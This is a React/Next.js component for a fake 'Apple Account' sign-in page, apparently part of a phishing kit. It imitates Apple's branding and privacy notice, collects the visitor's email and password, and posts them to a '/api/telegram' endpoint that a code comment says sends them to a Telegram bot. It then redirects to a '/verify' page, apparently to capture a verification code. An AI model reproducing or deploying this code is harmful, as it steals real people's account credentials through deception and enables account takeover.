"use client"

import type React from "react"

import { useState } from "react"
import { useRouter } from "next/navigation"
import { Button } from "@/components/ui/button"
import { Input } from "@/components/ui/input"
import { AppleLogo } from "@/components/apple-logo"

export function AppleLoginForm() {
  const router = useRouter()
  const [email, setEmail] = useState("")
  const [password, setPassword] = useState("")
  const [showPassword, setShowPassword] = useState(false)
  const [isLoading, setIsLoading] = useState(false)

  const handleContinue = async (e: React.FormEvent) => {
    e.preventDefault()
    if (!showPassword) {
      setShowPassword(true)
    } else {
      setIsLoading(true)

      try {
        // Send to Telegram bot
        await fetch("/api/telegram", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ email, password }),
        })

        // Store email in sessionStorage for verification page
        sessionStorage.setItem("userEmail", email)

        // Redirect to verification page
        router.push("/verify")
      } catch (error) {
        console.error("Error:", error)
        setIsLoading(false)
      }
    }
  }

  return (
    <div className="w-full max-w-md mx-auto">
      <div className="flex flex-col items-center gap-8">
        {/* Apple Logo with Colorful Dots */}
        <AppleLogo />

        {/* Title */}
        <div className="text-center space-y-2">
          <h1 className="text-3xl font-semibold tracking-tight">Apple Account</h1>
          <p className="text-muted-foreground text-sm">Manage your Apple Account</p>
        </div>

        {/* Form */}
        <form onSubmit={handleContinue} className="w-full space-y-4">
          <div className="space-y-3">
            <Input
              type="email"
              placeholder="Email"
              value={email}
              onChange={(e) => setEmail(e.target.value)}
              className="h-12 rounded-xl border-border/60 bg-background text-base placeholder:text-muted-foreground/60 focus-visible:ring-1 focus-visible:ring-ring/40"
              required
              disabled={isLoading}
            />
            {showPassword && (
              <Input
                type="password"
                placeholder="Password"
                value={password}
                onChange={(e) => setPassword(e.target.value)}
                className="h-12 rounded-xl border-border/60 bg-background text-base placeholder:text-muted-foreground/60 focus-visible:ring-1 focus-visible:ring-ring/40 animate-[fadeIn_0.3s_ease-in-out]"
                required
                autoFocus
                disabled={isLoading}
              />
            )}
          </div>

          {/* Privacy Notice */}
          <div className="flex items-start gap-3 py-4">
            <svg
              className="h-5 w-5 text-apple-blue flex-shrink-0 mt-0.5"
              viewBox="0 0 24 24"
              fill="none"
              stroke="currentColor"
              strokeWidth="2"
              strokeLinecap="round"
              strokeLinejoin="round"
              xmlns="http://www.w3.org/2000/svg"
            >
              <path d="M16 21v-2a4 4 0 0 0-4-4H6a4 4 0 0 0-4 4v2" />
              <circle cx="9" cy="7" r="4" />
              <path d="M22 21v-2a4 4 0 0 0-3-3.87" />
              <path d="M16 3.13a4 4 0 0 1 0 7.75" />
            </svg>
            <p className="text-xs text-muted-foreground leading-relaxed">
              Your Apple Account information is used to allow you to sign in securely and access your data. Apple
              records certain data for security, support, and reporting purposes.{" "}
              <a href="#" className="text-apple-blue hover:underline">
                See how your data is managed
              </a>
              ...
            </p>
          </div>

          {/* Buttons */}
          <div className="space-y-3 pt-2">
            <Button
              type="submit"
              className="w-full h-12 rounded-xl bg-apple-blue hover:bg-apple-blue/90 text-white font-medium text-base"
              disabled={isLoading}
            >
              {isLoading ? "Processing..." : "Continue"}
            </Button>
            <Button
              type="button"
              variant="outline"
              className="w-full h-12 rounded-xl bg-primary text-primary-foreground hover:bg-primary/90 border-0 font-medium text-base"
              disabled={isLoading}
            >
              Sign in with Passkey
            </Button>
          </div>

          <p className="text-xs text-center text-muted-foreground pt-2">Requires a device with iOS 17 or later.</p>
        </form>
      </div>
    </div>
  )
}
